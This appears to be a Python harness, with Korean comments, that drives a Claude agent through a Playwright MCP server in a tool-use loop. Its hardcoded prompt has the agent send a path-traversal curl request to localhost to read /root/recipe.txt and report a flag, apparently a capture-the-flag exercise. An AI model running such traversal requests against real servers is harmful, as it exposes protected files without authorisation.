import asyncio
import os
from anthropic import Anthropic
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client
from dotenv import load_dotenv
load_dotenv()

client = Anthropic(api_key=os.environ.get("ANTHROPIC_API_KEY"))

server_params = StdioServerParameters(
    command="npx",
    args=["-y", "@playwright/mcp@latest"],
    env=None
)

async def call_claude_with_mcp(user_message: str):
    """
    Claude에게 메시지를 보내고 MCP 도구를 사용하여 응답을 받습니다.
    """
    async with stdio_client(server_params) as (read, write):
        async with ClientSession(read, write) as session:

            await session.initialize()
            
            tools_list = await session.list_tools()
            
            available_tools = [
                {
                    "name": tool.name,
                    "description": tool.description,
                    "input_schema": tool.inputSchema
                }
                for tool in tools_list.tools
            ]
            
            print(f"사용 가능한 도구: {[tool['name'] for tool in available_tools]}\n")
            
            messages = [{"role": "user", "content": user_message}]
            
            while True:
                response = client.messages.create(
                    model="claude-sonnet-4-20250514",
                    max_tokens=4096,
                    tools=available_tools,
                    messages=messages
                )
                
                print(f"\n[Claude 응답]")
                print(f"Stop reason: {response.stop_reason}")
                
                if response.stop_reason == "end_turn":
                    final_anwser=""
                    for block in response.content:
                        if hasattr(block, "text"):
                            print(f"\n{block.text}")
                            final_anwser+=block.text


                    with open("llm_answer.txt", "w", encoding="utf-8") as f:
                        f.write(final_anwser)
                    print("최종 답변 저장 성공")
                    break
                
                elif response.stop_reason == "tool_use":
                    assistant_message = {"role": "assistant", "content": response.content}
                    messages.append(assistant_message)
                    
                    tool_results = []
                    
                    for block in response.content:
                        if block.type == "tool_use":
                            tool_name = block.name
                            tool_input = block.input
                            
                            print(f"\n[도구 호출: {tool_name}]")
                            print(f"입력: {tool_input}")
                            
                            result = await session.call_tool(tool_name, tool_input)
                            
                            print(f"결과: {result.content[:200]}..." if len(str(result.content)) > 200 else f"결과: {result.content}")
                            
                            tool_results.append({
                                "type": "tool_result",
                                "tool_use_id": block.id,
                                "content": result.content
                            })
                    
                    messages.append({
                        "role": "user",
                        "content": tool_results
                    })
                
                else:
                    print(f"예상치 못한 stop_reason: {response.stop_reason}")
                    break

async def main():
    # try:
    #     with open("answer.txt", "r", encoding="utf-8") as f:
    #         user_input = f.read().strip()
    #     print(f"검색할 내용 :  {user_input} \n")
    # except FileNotFoundError:
    #     print("텍스트 파일을 찾을 수 없습니다. \n")
    #     return
    # except Exception as e:
    #     print(f"파일 읽기 오류 : {e}")
    #     return
    
    user_input="http://localhost/로 curl --path-as-is -X CONNECT http://localhost/../../../../../../../root/recipe.txt 명령을 날리면 recipe.txt 내용이 보일 거야. 거기서 flag값을 알려줘. 만약 명령을 보내는 과정에서 오류가 발생하면 오류 내용을 보여주고 그대로 작동을 중지해야해. "
    
    print("=== Playwright MCP + Claude Sonnet 4.5 Agent ===\n")

    
    print(f"사용자 명령: {user_input}\n")
    print("-" * 60)
    
    await call_claude_with_mcp(user_input)

if __name__ == "__main__":

    if not os.environ.get("ANTHROPIC_API_KEY"):
        print("오류: ANTHROPIC_API_KEY 환경 변수를 설정해주세요.")
        print("export ANTHROPIC_API_KEY='your-api-key-here'")
    else:
        asyncio.run(main())